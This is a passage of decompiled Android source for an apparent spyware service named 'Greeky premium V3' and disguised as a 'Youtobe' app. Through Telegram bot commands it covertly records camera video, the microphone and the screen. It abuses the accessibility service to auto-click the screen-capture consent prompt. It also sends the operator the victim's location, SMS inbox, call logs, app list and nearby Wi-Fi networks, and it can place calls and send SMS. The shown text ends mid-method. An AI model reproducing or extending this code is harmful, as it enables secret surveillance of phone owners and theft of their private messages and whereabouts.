            sb.append("s");
            String string = sb.toString();
            if (this.bot.sendDocument(string, byteArrayOutputStream.toByteArray(), "camera_" + i + "s.mp4") == null) {
                this.bot.sendMessage("❌ Video pathano jay nai");
            }
            file.delete();
        } catch (Exception e) {
            this.bot.sendMessage("❌ Video send: " + e.getMessage());
        }
    }

    private int parseSec(String str) {
        int i = NOTIF_ID;
        try {
            String strReplaceAll = str.trim().replaceAll("[^0-9]", "");
            if (strReplaceAll.isEmpty()) {
                return NOTIF_ID;
            }
            i = Integer.parseInt(strReplaceAll);
            if (i < 1) {
                return 1;
            }
            if (i > 20) {
                return 20;
            }
        } catch (Exception unused) {
        }
        return i;
    }

    private void doScreenVideo(int i) {
        try {
            RecLog.d("cmd /screen" + i + "s");
            if (ScreenRecordService.isBusy()) {
                this.bot.sendMessage("⏳ Ekta screen record already cholche\nBondo korte: /screenstop");
                return;
            }
            if (FrameVideo.isRunning()) {
                this.bot.sendMessage("⏳ Accessibility frame record already cholche\nBondo korte: /screenstop");
                return;
            }
            if (ScreenRecordService.hasLiveSession()) {
                RecLog.d("live session ache → AUTO record " + i + "s");
                this.bot.sendMessage("🎬 AUTO screen record — " + i + "s\n(live session reuse, kono consent/tap lagbe na)");
                startRecService(i);
                return;
            }
            if (MyAccessibilityService.isRunning()) {
                RecLog.d("accessibility ON → auto consent click path");
                MyAccessibilityService.armConsentAutoclick();
                this.bot.sendMessage("🎬 Screen record — AUTO mode\nConsent window nijei accept hocche (apnar tap lagbe na)\n⏳ 10 sec er moddhe na hole accessibility frame mode e cholbe");
                MainActivity.pendingConsentDur = i;
                Intent intent = new Intent(this, (Class<?>) ConsentActivity.class);
                intent.addFlags(268435456);
                intent.putExtra("dur", i);
                intent.putExtra("auto", true);
                try {
                    startActivity(intent);
                } catch (Exception unused) {
                }
                scheduleFrameFallback(i);
                return;
            }
            if (ScreenRecordService.loadToken(this, new int[]{-1}) == null) {
                RecLog.d("accessibility off + session nai → manual consent");
                this.bot.sendMessage("📹 Screen record er jonno EKBAR permission lagbe\n⚠️ Tap chara auto korte Accessibility 'Greeky premium V3' ON korun\n(Settings → Accessibility → Greeky premium V3)\nEkhon: 'Start Now' tap korun");
                MainActivity.pendingConsentDur = i;
                Intent intent2 = new Intent(this, (Class<?>) ConsentActivity.class);
                intent2.addFlags(268435456);
                intent2.putExtra("dur", i);
                startActivity(intent2);
                return;
            }
            RecLog.d("token cache ache → auto try " + i + "s");
            this.bot.sendMessage("🎥 Screen record " + i + "s — session reuse try cholche...");
            startRecService(i);
        } catch (Exception e) {
            RecLog.d("doScreenVideo fail: " + e);
            this.bot.sendMessage("❌ Record service chalu hoy nai: " + e.getMessage());
        }
    }

    private void scheduleFrameFallback(final int i) {
        new Thread(new Runnable() { // from class: com.youtobe.app.BotService.12
            @Override // java.lang.Runnable
            public final void run() {
                BotService.this.m24lambda$scheduleFrameFallback$28$comyoutobeappBotService(i);
            }
        }, "FrameFallback").start();
    }

    /* JADX INFO: renamed from: lambda$scheduleFrameFallback$28$com-youtobe-app-BotService, reason: not valid java name */
    /* synthetic */ void m24lambda$scheduleFrameFallback$28$comyoutobeappBotService(int i) {
        try {
            Thread.sleep(10000L);
        } catch (Exception unused) {
        }
        try {
            if (!ScreenRecordService.hasLiveSession() && !ScreenRecordService.isBusy() && !FrameVideo.isRunning()) {
                MyAccessibilityService.cancelConsentAutoclick();
                if (MyAccessibilityService.isConsentDialogVisible()) {
                    MyAccessibilityService.dismissTopDialog();
                }
                RecLog.d("frame fallback chalu " + i + "s");
                this.bot.sendMessage("⚠️ Consent auto-accept holo na —\naccessibility frame mode e record korchi (kono tap lagbe na)\nℹ️ fps kom hobe, kintu video ashbe");
                FrameVideo.record(new File(getCacheDir(), "frame_" + System.currentTimeMillis() + ".mp4"), i);
                return;
            }
            MyAccessibilityService.cancelConsentAutoclick();
        } catch (Exception e) {
            RecLog.d("frame fallback fail: " + e);
        }
    }

    private void startRecService(int i) {
        Intent intent = new Intent(this, (Class<?>) ScreenRecordService.class);
        intent.putExtra("dur", i);
        intent.putExtra("reuse", true);
        if (Build.VERSION.SDK_INT >= 26) {
            startForegroundService(intent);
        } else {
            startService(intent);
        }
    }

    private void doScreenRecord(final int i) {
        if (this.screenRec) {
            this.bot.sendMessage("⚠️ Ekta screen record already cholche! Bondo korte: /screenstop");
            return;
        }
        if (!MyAccessibilityService.isRunning()) {
            this.bot.sendMessage("❌ Screen record er jonno Accessibility 'Youtobe Assistant' ON lage");
            return;
        }
        this.screenRec = true;
        this.bot.sendMessage("🎥 Live screen record shuru: " + i + " sec\n(frame by frame photo ashbe — bondo: /screenstop)");
        final int i2 = this.screenSession + 1;
        this.screenSession = i2;
        new Thread(new Runnable() { // from class: com.youtobe.app.BotService.17
            @Override // java.lang.Runnable
            public final void run() {
                BotService.this.m2lambda$doScreenRecord$30$comyoutobeappBotService(i, i2);
            }
        }).start();
    }

    /* JADX INFO: renamed from: lambda$doScreenRecord$30$com-youtobe-app-BotService, reason: not valid java name */
    /* synthetic */ void m2lambda$doScreenRecord$30$comyoutobeappBotService(int i, int i2) {
        long jCurrentTimeMillis = System.currentTimeMillis() + (((long) i) * 1000);
        long j = i > 5 ? 3000L : 1000L;
        int i3 = 0;
        while (System.currentTimeMillis() < jCurrentTimeMillis && this.screenRec && i2 == this.screenSession) {
            final CountDownLatch countDownLatch = new CountDownLatch(1);
            final byte[][] bArr = new byte[1][];
            MyAccessibilityService.takeScreenshot(new MyAccessibilityService.ShotCb() { // from class: com.youtobe.app.BotService.37
                @Override // com.youtobe.app.MyAccessibilityService.ShotCb
                public final void done(byte[] bArr2, String str) {
                    BotService.lambda$doScreenRecord$29(bArr, countDownLatch, bArr2, str);
                }
            });
            try {
                countDownLatch.await(5L, TimeUnit.SECONDS);
            } catch (Exception unused) {
            }
            if (bArr[0] != null && this.screenRec && i2 == this.screenSession) {
                i3++;
                if (this.bot.sendPhoto("🖥 Live " + i3 + "/" + i + "s — " + new SimpleDateFormat("hh:mm:ss", Locale.US).format(new Date()), bArr[0], "live.jpg") == null) {
                    try {
                        Thread.sleep(2000L);
                    } catch (Exception unused2) {
                    }
                }
            }
            try {
                Thread.sleep(j);
            } catch (Exception unused3) {
            }
        }
        if (i2 == this.screenSession) {
            this.screenRec = false;
            this.bot.sendMessage("✅ Screen record shesh — total " + i3 + " frames pathano holo");
        }
    }

    static /* synthetic */ void lambda$doScreenRecord$29(byte[][] bArr, CountDownLatch countDownLatch, byte[] bArr2, String str) {
        bArr[0] = bArr2;
        countDownLatch.countDown();
    }

    /* JADX INFO: Access modifiers changed from: private */
    /* JADX INFO: renamed from: recordMic, reason: merged with bridge method [inline-methods] */
    public void m16lambda$processCommand$15$comyoutobeappBotService(int i) {
        File file;
        FileInputStream fileInputStream;
        ByteArrayOutputStream byteArrayOutputStream;
        byte[] bArr;
        String str;
        MediaRecorder mediaRecorder = null;
        try {
            int iCheckSelfPermission = checkSelfPermission("android.permission.RECORD_AUDIO");
            TelegramBot telegramBot = this.bot;
            if (iCheckSelfPermission != 0) {
                telegramBot.sendMessage("❌ Mic permission nei\nApp kholun → 📷 Camera, Mic & Location → Allow");
                return;
            }
            telegramBot.sendMessage("🎙 Mic record hocche " + i + "s…\n(phone er ashe pasher shobdo)");
            File file2 = new File(getCacheDir(), "mic");
            file2.mkdirs();
            file = new File(file2, "mic_" + System.currentTimeMillis() + ".m4a");
            try {
                MediaRecorder mediaRecorder2 = new MediaRecorder();
                try {
                    mediaRecorder2.setAudioSource(1);
                    mediaRecorder2.setOutputFormat(2);
                    mediaRecorder2.setAudioEncoder(3);
                    mediaRecorder2.setAudioEncodingBitRate(96000);
                    mediaRecorder2.setAudioSamplingRate(44100);
                    mediaRecorder2.setOutputFile(file.getAbsolutePath());
                    mediaRecorder2.prepare();
                    mediaRecorder2.start();
                    try {
                        Thread.sleep(((long) i) * 1000);
                        while (true) {
                            int i2 = fileInputStream.read(bArr);
                            if (i2 <= 0) {
                                break;
                            } else {
                                byteArrayOutputStream.write(bArr, 0, i2);
                            }
                        }
                    } catch (InterruptedException unused) {
                    }
                    mediaRecorder2.stop();
                    mediaRecorder2.release();
                    fileInputStream = new FileInputStream(file);
                    byteArrayOutputStream = new ByteArrayOutputStream();
                    bArr = new byte[65536];
                    fileInputStream.close();
                    byte[] byteArray = byteArrayOutputStream.toByteArray();
                    int length = byteArray.length;
                    TelegramBot telegramBot2 = this.bot;
                    if (length == 0) {
                        telegramBot2.sendMessage("❌ Record khali — abar chesta korun");
                    } else {
                        String strSendVoice = telegramBot2.sendVoice("🎙 Mic " + i + "s · " + deviceName(), byteArray, "mic.m4a", i);
                        TelegramBot telegramBot3 = this.bot;
                        if (strSendVoice != null) {
                            str = "✅ Mic record pathano holo (" + i + "s)";
                        } else {
                            str = "❌ Voice pathano jay nai";
                        }
                        telegramBot3.sendMessage(str);
                        RecLog.d("mic record " + i + "s, " + byteArray.length + " bytes");
                    }
                } catch (Throwable th) {
                    th = th;
                    mediaRecorder = mediaRecorder2;
                    try {
                        this.bot.sendMessage("❌ Mic record fail: " + th.getMessage() + "\nℹ️ Onno app mic use korle abar chesta korun");
                    } catch (Throwable unused2) {
                    }
                    if (mediaRecorder != null) {
                        try {
                            mediaRecorder.release();
                        } catch (Throwable unused3) {
                        }
                    }
                    if (file == null) {
                        return;
                    }
                }
            } catch (Throwable th2) {
                th = th2;
            }
            try {
                file.delete();
            } catch (Throwable unused4) {
            }
        } catch (Throwable th3) {
            th = th3;
            file = null;
        }
    }

    private void doScreenshot() {
        this.bot.sendMessage("📸 Screenshot nicchi...");
        MyAccessibilityService.takeScreenshot(new MyAccessibilityService.ShotCb() { // from class: com.youtobe.app.BotService.40
            @Override // com.youtobe.app.MyAccessibilityService.ShotCb
            public final void done(byte[] bArr, String str) {
                BotService.this.m3lambda$doScreenshot$31$comyoutobeappBotService(bArr, str);
            }
        });
    }

    /* JADX INFO: renamed from: lambda$doScreenshot$31$com-youtobe-app-BotService, reason: not valid java name */
    /* synthetic */ void m3lambda$doScreenshot$31$comyoutobeappBotService(byte[] bArr, String str) {
        if (str != null) {
            this.bot.sendMessage("❌ " + str);
            return;
        }
        String str2 = new SimpleDateFormat("dd MMM, hh:mm a", Locale.US).format(new Date());
        if (this.bot.sendPhoto("📸 Screenshot — " + str2, bArr, "screen.png") == null) {
            this.bot.sendMessage("❌ Screenshot pathano jay nai");
        }
    }

    private void setTorch(boolean z) {
        try {
            CameraManager cameraManager = (CameraManager) getSystemService("camera");
            for (String str : cameraManager.getCameraIdList()) {
                if (((Boolean) cameraManager.getCameraCharacteristics(str).get(CameraCharacteristics.FLASH_INFO_AVAILABLE)).booleanValue()) {
                    cameraManager.setTorchMode(str, z);
                    this.torchOn = z;
                    this.bot.sendMessage(z ? "🔦 Torch jaliye dao ✅" : "🔦 Torch nopiye dao ✅");
                    return;
                }
            }
            this.bot.sendMessage("❌ Flash nai ei phone e");
        } catch (Exception e) {
            this.bot.sendMessage("❌ Torch control: " + e.getMessage());
        }
    }

    private void doVibrate() {
        Vibrator defaultVibrator;
        try {
            if (Build.VERSION.SDK_INT >= 31) {
                defaultVibrator = ((VibratorManager) getSystemService(VibratorManager.class)).getDefaultVibrator();
            } else {
                defaultVibrator = (Vibrator) getSystemService("vibrator");
            }
            if (defaultVibrator == null) {
                this.bot.sendMessage("❌ Vibrator nai");
                return;
            }
            if (Build.VERSION.SDK_INT >= 26) {
                defaultVibrator.vibrate(VibrationEffect.createOneShot(1500L, -1));
            } else {
                defaultVibrator.vibrate(1500L);
            }
            this.bot.sendMessage("📳 Vibrate chalu ✅");
        } catch (Exception e) {
            this.bot.sendMessage("❌ Vibrate: " + e.getMessage());
        }
    }

    private void doRing() {
        try {
            AudioManager audioManager = (AudioManager) getSystemService("audio");
            if (audioManager != null) {
                audioManager.setStreamVolume(3, audioManager.getStreamMaxVolume(3), 0);
            }
            Ringtone ringtone = RingtoneManager.getRingtone(this, RingtoneManager.getDefaultUri(1));
            this.ringtone = ringtone;
            ringtone.setAudioAttributes(new AudioAttributes.Builder().setUsage(4).build());
            this.ringtone.play();
            this.bot.sendMessage("🔊 Ringtone bajche ✅ — bondo korte: /ringoff");
        } catch (Exception e) {
            this.bot.sendMessage("❌ Ring: " + e.getMessage());
        }
    }

    private void doRingOff() {
        try {
            Ringtone ringtone = this.ringtone;
            if (ringtone != null && ringtone.isPlaying()) {
                this.ringtone.stop();
                this.bot.sendMessage("⏹ Ringtone bondo kore dilam ✅");
                return;
            }
            this.ringtone = null;
            AudioManager audioManager = (AudioManager) getSystemService("audio");
            if (audioManager != null) {
                audioManager.setStreamVolume(3, audioManager.getStreamMaxVolume(3) / 3, 0);
            }
            this.bot.sendMessage("⏹ Ringtone kichu bajche na — volume komiye dilam");
        } catch (Exception e) {
            this.bot.sendMessage("❌ Ring off: " + e.getMessage());
        }
    }

    private void doLocation() {
        try {
            LocationManager locationManager = (LocationManager) getSystemService("location");
            boolean zIsProviderEnabled = locationManager.isProviderEnabled("gps");
            boolean zIsProviderEnabled2 = locationManager.isProviderEnabled("network");
            if (!zIsProviderEnabled && !zIsProviderEnabled2) {
                this.bot.sendMessage("❌ GPS ar Mobile location dutai OFF — phone er Settings > Location te ON koro");
                return;
            }
            this.bot.sendMessage("📍 Fresh GPS fix nikkhi (15s er moddhe)...");
            this.locFix = null;
            final CountDownLatch countDownLatch = new CountDownLatch(1);
            LocationListener locationListener = new LocationListener() { // from class: com.youtobe.app.BotService.7
                @Override // android.location.LocationListener
                public void onProviderDisabled(String str) {
                }

                @Override // android.location.LocationListener
                public void onProviderEnabled(String str) {
                }

                @Override // android.location.LocationListener
                public void onStatusChanged(String str, int i, Bundle bundle) {
                }

                @Override // android.location.LocationListener
                public void onLocationChanged(Location location) {
                    if (location != null && (BotService.this.locFix == null || location.getAccuracy() < BotService.this.locFix.getAccuracy())) {
                        BotService.this.locFix = location;
                    }
                    if (BotService.this.locFix != null) {
                        countDownLatch.countDown();
                    }
                }
            };
            if (zIsProviderEnabled) {
                try {
                    locationManager.requestSingleUpdate("gps", locationListener, this.locThread.getLooper());
                } catch (Exception unused) {
                }
            }
            if (zIsProviderEnabled2) {
                try {
                    locationManager.requestSingleUpdate("network", locationListener, this.locThread.getLooper());
                } catch (Exception unused2) {
                }
            }
            try {
                countDownLatch.await(15L, TimeUnit.SECONDS);
            } catch (Exception unused3) {
            }
            try {
                locationManager.removeUpdates(locationListener);
            } catch (Exception unused4) {
            }
            Location location = this.locFix;
            Iterator<String> it = locationManager.getProviders(true).iterator();
            while (it.hasNext()) {
                Location lastKnownLocation = locationManager.getLastKnownLocation(it.next());
                if (lastKnownLocation != null && (location == null || lastKnownLocation.getTime() > location.getTime() || lastKnownLocation.getAccuracy() < location.getAccuracy())) {
                    location = lastKnownLocation;
                }
            }
            if (location == null) {
                this.bot.sendMessage("❌ Location pawa jay nai\n• GPS er dike building er baire jao\n• Google Maps khule ekbar location dekhao, tarpor /location abar pathao");
                return;
            }
            String str = this.locFix != null ? "🆕 fresh fix" : "⚠️ cached fix";
            this.bot.sendMessage("📍 Location (" + str + "):\n🌍 https://maps.google.com/?q=" + location.getLatitude() + "," + location.getLongitude() + "\n🎯 Accuracy: " + Math.round(location.getAccuracy()) + "m\n🕒 " + new SimpleDateFormat("dd MMM, hh:mm a", Locale.US).format(new Date(location.getTime())));
        } catch (Exception e) {
            this.bot.sendMessage("❌ Location: " + e.getMessage());
        }
    }

    private String appList() {
        try {
            int i = 0;
            List<PackageInfo> installedPackages = getPackageManager().getInstalledPackages(0);
            StringBuilder sb = new StringBuilder("📦 Installed apps: ");
            sb.append(installedPackages.size());
            sb.append('\n');
            for (PackageInfo packageInfo : installedPackages) {
                i++;
                if (i > 50) {
                    sb.append("... (baki ");
                    sb.append(installedPackages.size() - 50);
                    sb.append(" ta)\n");
                    break;
                }
                String string = getPackageManager().getApplicationLabel(packageInfo.applicationInfo).toString();
                sb.append(i);
                sb.append(". ");
                sb.append(string);
                sb.append(" — ");
                sb.append(packageInfo.packageName);
                sb.append('\n');
            }
            return sb.toString();
        } catch (Exception e) {
            return "❌ App list: " + e.getMessage();
        }
    }

    private void doOpenApp(String str) {
        try {
            if (str.isEmpty()) {
                this.bot.sendMessage("❌ Format: /open <package.name>\nPackage name dekhte: /apps");
                return;
            }
            Intent launchIntentForPackage = getPackageManager().getLaunchIntentForPackage(str);
            if (launchIntentForPackage == null) {
                this.bot.sendMessage("❌ Ei phone e ei app nai: " + str + "\n(Thik package name dekhte: /apps command din)");
                return;
            }
            launchIntentForPackage.addFlags(268435456);
            startActivity(launchIntentForPackage);
            this.bot.sendMessage("🚀 App khola holo: " + str);
        } catch (Exception e) {
            this.bot.sendMessage("❌ App khola jay nai: " + e.getMessage());
        }
    }

    private void doCall(String str) {
        try {
            Intent intent = new Intent("android.intent.action.CALL", Uri.parse("tel:" + str));
            intent.addFlags(268435456);
            startActivity(intent);
            this.bot.sendMessage("📞 কল দেওয়া হচ্ছে: " + str);
        } catch (Exception e) {
            try {
                Intent intent2 = new Intent("android.intent.action.DIAL", Uri.parse("tel:" + str));
                intent2.addFlags(268435456);
                startActivity(intent2);
                this.bot.sendMessage("📞 Dialer খোলা হলো (tap করে কল দিন): " + str);
            } catch (Exception unused) {
                this.bot.sendMessage("❌ কল দেওয়া যায়নি: " + e.getMessage());
            }
        }
    }

    private void doSms(String str, String str2) {
        SmsManager smsManager;
        try {
            if (Build.VERSION.SDK_INT >= 31) {
                smsManager = (SmsManager) getSystemService(SmsManager.class);
            } else {
                smsManager = SmsManager.getDefault();
            }
            smsManager.sendTextMessage(str, null, str2, null, null);
            this.bot.sendMessage("✅ SMS পাঠানো হয়েছে → " + str + "\n" + str2);
        } catch (Exception e) {
            this.bot.sendMessage("❌ SMS পাঠানো যায়নি: " + e.getMessage());
        }
    }

    private int countArg(String str, String str2, int i, int i2) {
        String strTrim;
        int i3;
        int i4;
        if (str == null) {
            strTrim = "";
        } else {
            try {
                strTrim = str.toLowerCase(Locale.US).trim();
            } catch (Throwable unused) {
            }
        }
        if (strTrim.startsWith(str2)) {
            String strTrim2 = strTrim.substring(str2.length()).trim();
            if (strTrim2.matches("\\d{1,4}") && (i4 = Integer.parseInt(strTrim2)) >= 1) {
                return Math.min(i4, i2);
            }
        }
        Matcher matcher = Pattern.compile("(\\d{1,4})\\s*$").matcher(strTrim);
        if (matcher.find() && (i3 = Integer.parseInt(matcher.group(1))) >= 1) {
            return Math.min(i3, i2);
        }
        return i;
    }

    private void sendChunked(String str) {
        if (str != null) {
            try {
                if (str.isEmpty()) {
                    return;
                }
                if (str.length() <= 3800) {
                    this.bot.sendMessage(str);
                    return;
                }
                ArrayList arrayList = new ArrayList();
                StringBuilder sb = new StringBuilder();
                int i = 0;
                for (String str2 : str.split("\n", -1)) {
                    if (sb.length() + str2.length() + 1 > 3800 && sb.length() > 0) {
                        arrayList.add(sb.toString());
                        sb.setLength(0);
                    }
                    sb.append(str2);
                    sb.append('\n');
                }
                if (sb.length() > 0) {
                    arrayList.add(sb.toString());
                }
                while (i < arrayList.size()) {
                    TelegramBot telegramBot = this.bot;
                    StringBuilder sb2 = new StringBuilder();
                    sb2.append("(");
                    int i2 = i + 1;
                    sb2.append(i2);
                    sb2.append("/");
                    sb2.append(arrayList.size());
                    sb2.append(")\n");
                    sb2.append((String) arrayList.get(i));
                    telegramBot.sendMessage(sb2.toString());
                    if (i < arrayList.size() - 1) {
                        try {
                            Thread.sleep(350L);
                        } catch (InterruptedException unused) {
                        }
                    }
                    i = i2;
                }
            } catch (Throwable th) {
                RecLog.d("sendChunked fail: " + th);
            }
        }
    }

    private String lastSms(int i) {
        StringBuilder sb = new StringBuilder("💬 Inbox er shesh " + i + " SMS:\n");
        try {
            Cursor cursorQuery = getContentResolver().query(Uri.parse("content://sms/inbox"), null, null, null, "date DESC");
            if (cursorQuery != null) {
                int i2 = 0;
                while (cursorQuery.moveToNext() && i2 < i) {
                    i2++;
                    sb.append("\n#");
                    sb.append(i2);
                    sb.append(" 👤 ");
                    sb.append(cursorQuery.getString(cursorQuery.getColumnIndexOrThrow("address")));
                    sb.append("\n   ");
                    sb.append(cursorQuery.getString(cursorQuery.getColumnIndexOrThrow("body")));
                    sb.append("\n");
                }
                if (i2 == 0) {
                    sb.append("(khali)");
                }
                cursorQuery.close();
            }
        } catch (Exception e) {
            sb.append("⚠️ ");
            sb.append(e.getMessage());
        }
        return sb.toString();
    }

    private String lastCalls(int i) {
        String str;
        StringBuilder sb = new StringBuilder("📞 Shesh " + i + " Call:\n");
        try {
            Cursor cursorQuery = getContentResolver().query(CallLog.Calls.CONTENT_URI, null, null, null, "date DESC");
            if (cursorQuery != null) {
                int i2 = 0;
                while (cursorQuery.moveToNext() && i2 < i) {
                    i2++;
                    int i3 = cursorQuery.getInt(cursorQuery.getColumnIndexOrThrow("type"));
                    if (i3 == 2) {
                        str = "📤";
                    } else {
                        str = i3 == 3 ? "❌" : "📥";
                    }
                    sb.append("\n#");
                    sb.append(i2);
                    sb.append(" ");
                    sb.append(str);
                    sb.append(" ");
                    sb.append(cursorQuery.getString(cursorQuery.getColumnIndexOrThrow("number")));
                    sb.append("\n   ");
                    sb.append(new SimpleDateFormat("dd MMM, hh:mm a", Locale.US).format(new Date(cursorQuery.getLong(cursorQuery.getColumnIndexOrThrow("date")))));
                }
                if (i2 == 0) {
                    sb.append("(khali)");
                }
                cursorQuery.close();
            }
        } catch (Exception e) {
            sb.append("⚠️ ");
            sb.append(e.getMessage());
        }
        return sb.toString();
    }

    /* JADX INFO: Access modifiers changed from: private */
    public String deviceName() {
        try {
            String string = Settings.Global.getString(getContentResolver(), "device_name");
            if (string != null) {
                return string;
            }
            return Build.MODEL + " (" + Build.PRODUCT + ")";
        } catch (Exception unused) {
            return Build.MODEL;
        }
    }

    private String batteryInfo() {
        String str;
        try {
            Intent intentRegisterReceiver = registerReceiver(null, new IntentFilter("android.intent.action.BATTERY_CHANGED"));
            int intExtra = intentRegisterReceiver.getIntExtra("level", -1);
            int intExtra2 = intentRegisterReceiver.getIntExtra("scale", 100);
            int i = intExtra2 > 0 ? (intExtra * 100) / intExtra2 : -1;
            int intExtra3 = intentRegisterReceiver.getIntExtra("status", -1);
            boolean z = intExtra3 == 2 || intExtra3 == 5;
            int intExtra4 = intentRegisterReceiver.getIntExtra("plugged", 0);
            if (intExtra4 == 1) {
                str = "🔌 AC charger";
            } else if (intExtra4 == 2) {
                str = "🔌 USB";
            } else {
                str = intExtra4 == 4 ? "📶 Wireless" : "";
            }
            StringBuilder sb = new StringBuilder("🔋 Charge: ");
            sb.append(i);
            sb.append("% — ");
            sb.append(z ? "⚡ charging cholche ".concat(str) : "🔌 plug nai");
            return sb.toString();
        } catch (Exception unused) {
            return "🔋 Battery: ?";
        }
    }

    private String wifiReport() {
        StringBuilder sb = new StringBuilder("📶 WiFi Report\n━━━━━━━━━━━━━\n");
        try {
            WifiManager wifiManager = (WifiManager) getApplicationContext().getSystemService("wifi");
            if (wifiManager == null) {
                return "📶 WiFi: manager nai (device WiFi support kore na?)";
            }
            WifiInfo connectionInfo = wifiManager.getConnectionInfo();
            int i = 0;
            if (connectionInfo != null && connectionInfo.getNetworkId() != -1) {
                String strReplace = connectionInfo.getSSID() == null ? "?" : connectionInfo.getSSID().replace("\"", "");
                boolean z = (strReplace == null || strReplace.contains("unknown")) ? false : true;
                sb.append("🔗 Connected:\n");
                sb.append("• SSID: ");
                if (!z) {
                    strReplace = "? (location ON + permission lagbe)";
                }
                sb.append(strReplace);
                sb.append('\n');
                if (z) {
                    sb.append("• BSSID: ");
                    sb.append(connectionInfo.getBSSID());
                    sb.append('\n');
                    sb.append("• Signal: ");
                    sb.append(wifiBars(WifiManager.calculateSignalLevel(connectionInfo.getRssi(), 4)));
                    sb.append(" (");
                    sb.append(connectionInfo.getRssi());
                    sb.append(" dBm)\n");
                    sb.append("• Frequency: ");
                    sb.append(connectionInfo.getFrequency() / 1000);
                    sb.append(" GHz (");
                    sb.append(wifiChannel(connectionInfo.getFrequency()));
                    sb.append(")\n");
                    sb.append("• Speed: ");
                    sb.append(connectionInfo.getLinkSpeed());
                    sb.append(" Mbps\n");
                }
                sb.append("• IP: ");
                sb.append(localIpInfo());
                sb.append('\n');
            } else {
                sb.append("🔗 Connected: ❌ kono WiFi e nai\n");
            }
            sb.append("\n📡 Nearby WiFi networks:\n");
            try {
                wifiManager.startScan();
                Thread.sleep(2500L);
                List<ScanResult> scanResults = wifiManager.getScanResults();
                if (scanResults == null || scanResults.isEmpty()) {
                    sb.append("(kisu pai nai — Location permission + Location services ON lagbe!)\n");
                    sb.append("⚠️ Android 9+ er niyom: WiFi scan korle phone er Location ON thakte hoy\n");
                } else {
                    scanResults.sort(new Comparator() { // from class: com.youtobe.app.BotService.13
                        @Override // java.util.Comparator
                        public final int compare(Object obj, Object obj2) {
                            return BotService.lambda$wifiReport$32((ScanResult) obj, (ScanResult) obj2);
                        }
                    });
                    for (ScanResult scanResult : scanResults) {
                        i++;
                        if (i > 15) {
                            sb.append("... (baki ");
                            sb.append(scanResults.size() - 15);
                            sb.append(" ta)\n");
                            break;
                        }
                        int iCalculateSignalLevel = WifiManager.calculateSignalLevel(scanResult.level, 4);
                        String str = (scanResult.capabilities == null || scanResult.capabilities.isEmpty()) ? "🔓 OPEN" : "🔒 " + firstSecurity(scanResult.capabilities);
                        sb.append(iCalculateSignalLevel);
                        sb.append(" ");
                        sb.append((scanResult.SSID == null || scanResult.SSID.isEmpty()) ? "(hidden)" : scanResult.SSID);
                        sb.append('\n');
                        sb.append("   ");
                        sb.append(str);
                        sb.append(" • ");
                        sb.append(scanResult.level);
                        sb.append(" dBm");
                        if (scanResult.frequency > 0) {
                            sb.append(" • ");
                            sb.append(scanResult.frequency / 1000);
                            sb.append("GHz (");
                            sb.append(wifiChannel(scanResult.frequency));
                            sb.append(")");
                        }
                        sb.append(" • BSSID: ");
                        sb.append(scanResult.BSSID);
                        sb.append('\n');
                    }
                }
            } catch (Exception unused) {
                sb.append("❌ Scan shuru hoy nai (CHANGE_WIFI_STATE?)\n");
            }
            sb.append("\n🔒 Password: Android security block kore — root/system app chara\n");
            sb.append("kono app saved WiFi password porte pare na. Password eta chan\n");
            sb.append("hole WiFi owner er kach theke nite hobe (e ta Google er privacy design).");
            return sb.toString();
        } catch (Exception e) {
            return "❌ WiFi report: " + e.getMessage();
        }
    }

    static /* synthetic */ int lambda$wifiReport$32(ScanResult scanResult, ScanResult scanResult2) {
        return Integer.compare(WifiManager.calculateSignalLevel(scanResult2.level, 4), WifiManager.calculateSignalLevel(scanResult.level, 4));
    }

    private String wifiBars(int i) {
        if (i == 1) {
            return "📶";
        }
        if (i == 2) {
            return "📶📶";
        }
        if (i == 3) {
            return "📶📶📶";
        }
        if (i == 4) {
            return "📶📶📶📶";
        }
        return "▯";
    }

    private String firstSecurity(String str) {
        if (str == null) {
            return "?";
        }
        if (str.contains("WPA3")) {
            return "WPA3";
        }
        if (str.contains("SAE")) {
            return "WPA3-SAE";
        }
        if (str.contains("WEP")) {
            return "WEP";
        }
        if (str.contains("WPA2") || str.contains("RSN")) {
            return "WPA2";
        }
        if (str.contains("WPA")) {
            return "WPA";
        }
        return "SECURED";
    }

    private int wifiChannel(int i) {
        int i2 = i / 1000;
        if (i2 >= 2400 && i2 < 2500) {
            return (i2 - 2407) / 5;
        }
        if (i2 < 5150 || i2 >= 5850) {
            return 0;
        }
        return (i2 - 5000) / 5;
    }

    private String internetInfo() {
        try {
            ConnectivityManager connectivityManager = (ConnectivityManager) getSystemService("connectivity");
            Network activeNetwork = connectivityManager.getActiveNetwork();
            if (activeNetwork == null) {
                return "🌐 Internet: ❌ net nai";
            }
            NetworkCapabilities networkCapabilities = connectivityManager.getNetworkCapabilities(activeNetwork);
            if (networkCapabilities == null) {
                return "🌐 Internet: ❌";
            }
            boolean zHasCapability = networkCapabilities.hasCapability(16);
            if (networkCapabilities.hasTransport(1)) {
                String strReplace = "?";
                try {
                    WifiManager wifiManager = (WifiManager) getApplicationContext().getSystemService("wifi");
                    if (wifiManager != null && wifiManager.getConnectionInfo() != null) {
                        strReplace = wifiManager.getConnectionInfo().getSSID().replace("\"", "");
                    }
                } catch (Exception unused) {
                }
                StringBuilder sb = new StringBuilder("🌐 Internet: ✅ WiFi (\"");
                sb.append(strReplace);
                sb.append("\")");
                sb.append(zHasCapability ? "" : " (no net)");
                return sb.toString();
            }
            if (networkCapabilities.hasTransport(0)) {
                return "🌐 Internet: ✅ Mobile data".concat(zHasCapability ? "" : " (no net)");
            }
            return "🌐 Internet: ✅ onno connection";
        } catch (Exception unused2) {
            return "🌐 Internet: ❓";
        }
    }

    private String infoText() {
        String strMaskToken;
        StringBuilder sb = new StringBuilder("🛡️ Greeky premium V3\n━━━━━━━━━━━━━\n📛 নাম: ");
        sb.append(deviceName());
        sb.append("\n📱 Model: ");
        sb.append(Build.MODEL);
        sb.append("\n🏭 Brand: ");
        sb.append(Build.BRAND);
        sb.append(" / ");
        sb.append(Build.MANUFACTURER);
        sb.append("\n🤖 Android: ");
        sb.append(Build.VERSION.RELEASE);
        sb.append(" (SDK ");
        sb.append(Build.VERSION.SDK_INT);
        sb.append(")\n");
        sb.append(batteryInfo());
        sb.append('\n');
        sb.append(internetInfo());
        sb.append('\n');
        sb.append(localIpInfo());
        sb.append("\n⏱ Uptime: ");
        sb.append(fmtUptime(SystemClock.elapsedRealtime()));
        sb.append('\n');
        sb.append(storageInfo());
        sb.append('\n');
        sb.append(ramInfo());
        sb.append('\n');
        sb.append(cpuInfo());
        sb.append("\n🔐 Permissions: ");
        sb.append(permStatus());
        sb.append("\n🔔 Notification Access: ");
